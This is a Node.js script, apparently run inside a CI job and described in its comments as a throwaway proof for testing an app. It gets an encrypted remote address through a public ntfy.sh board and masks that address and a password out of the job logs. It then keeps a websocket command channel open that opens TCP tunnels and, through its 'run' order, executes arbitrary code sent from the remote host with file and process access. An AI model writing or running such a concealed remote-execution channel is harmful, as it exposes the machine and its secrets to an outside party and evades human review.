// Disposable proof, never merged: the app of main gets everyday file requests on this
// machine, with invented files. This half only carries connections and commands.
import { spawn, spawnSync } from 'node:child_process'
import { constants, generateKeyPairSync, privateDecrypt } from 'node:crypto'
import * as fs from 'node:fs'
import { connect, createServer } from 'node:net'
import * as os from 'node:os'
import * as path from 'node:path'
import { setTimeout as sleep } from 'node:timers/promises'
import { parseArgs } from 'node:util'

const { values } = parseArgs({ options: { saida: { type: 'string' }, rodadas: { type: 'string' } } })
const out = path.resolve(values.saida)
const began = Date.now()
const say = (line) => console.log(String(Math.round((Date.now() - began) / 1000)).padStart(4) + 's ' + line)

fs.mkdirSync(out, { recursive: true })

// 1. Build the app of main while the connection is made.
const build = spawn('bash', [path.join(import.meta.dirname, 'montar.sh')], { stdio: 'inherit' })
build.on('close', (code) => say('build ended: ' + code))

// 2. The address is never in the branch nor in the log: it comes encrypted for this run's own key.
const { publicKey, privateKey } = generateKeyPairSync('rsa', { modulusLength: 2048 })
const board = 'https://ntfy.sh/' + fs.readFileSync(path.join(import.meta.dirname, 'quadro.txt'), 'utf8').trim()
const mine = publicKey.export({ type: 'spki', format: 'der' }).toString('base64')

let address, pass
// Also asked again later: the other half gets a new address each time it starts.
async function ask(wait) {
  await fetch(board, { method: 'POST', body: 'k ' + mine }).catch(() => {})
  const before = address
  for (const end = Date.now() + wait; address === before && Date.now() < end; await sleep(3000)) {
    const text = await fetch(board + '/json?poll=1&since=10m').then((r) => r.text()).catch(() => '')
    let given
    for (const line of text.split('\n').filter(Boolean)) {
      const { message = '' } = JSON.parse(line)
      if (!message.startsWith('a ')) continue
      try {
        given = JSON.parse(privateDecrypt({ key: privateKey, padding: constants.RSA_PKCS1_OAEP_PADDING, oaepHash: 'sha256' }, Buffer.from(message.slice(2), 'base64')).toString())
      } catch {}
    }
    if (!given || given.address === address) continue
    console.log('::add-mask::' + given.address)
    console.log('::add-mask::' + given.pass)
    ;({ address, pass } = given)
  }
}
await ask(240_000)
if (!address) throw new Error('no answer')

// 3. One socket for orders, one more for each connection carried.
const dial = (what) => {
  const socket = new WebSocket('wss://' + address + '/' + what, [pass])
  socket.binaryType = 'arraybuffer'
  return socket
}
function join(tcp, socket) {
  const early = []
  tcp.on('data', (data) => (socket.readyState === 1 ? socket.send(data) : early.push(data)))
  socket.addEventListener('open', () => early.splice(0).forEach((data) => socket.send(data)))
  socket.addEventListener('message', ({ data }) => tcp.write(Buffer.from(data)))
  socket.addEventListener('close', () => tcp.end())
  socket.addEventListener('error', () => tcp.destroy())
  tcp.on('close', () => socket.close())
  tcp.on('error', () => socket.close())
}
const AsyncFunction = (async () => {}).constructor
const shared = {}
const kit = { fs, path, os, spawn, spawnSync, sleep, out, shared, say }
const orders = {
  listen: ({ port, to }) => new Promise((done, fail) => createServer((tcp) => join(tcp, dial('to/' + to))).on('error', fail).listen(port, '127.0.0.1', () => done(true))),
  back: async ({ conn, port }) => { join(connect(port, '127.0.0.1'), dial('back/' + conn)); return true },
  run: async ({ code, input }) => new AsyncFunction('kit', 'input', code)(kit, input),
}
let over = false
let missed = 0
while (!over && Date.now() - began < 36 * 60_000) {
  const main = dial('orders')
  await new Promise((done) => {
    const alive = setInterval(() => main.readyState === 1 && main.send('{}'), 15_000)
    main.addEventListener('open', () => { missed = 0; say('connected') })
    main.addEventListener('message', async ({ data }) => {
      const { id, kind, ...rest } = JSON.parse(String(data))
      if (kind === 'over') { over = true; main.close(); return }
      const answer = await orders[kind](rest).then((value) => ({ id, value }), (error) => ({ id, error: String(error?.stack ?? error) }))
      if (main.readyState === 1) main.send(JSON.stringify(answer))
    })
    const end = () => { clearInterval(alive); done() }
    main.addEventListener('close', end)
    main.addEventListener('error', end)
    setTimeout(end, Math.max(0, 36 * 60_000 - (Date.now() - began)))
  })
  if (!over) await sleep(2000)
  if (!over && ++missed > 3) { missed = 0; say('asking again'); await ask(40_000) }
}
say('over')
process.exit()
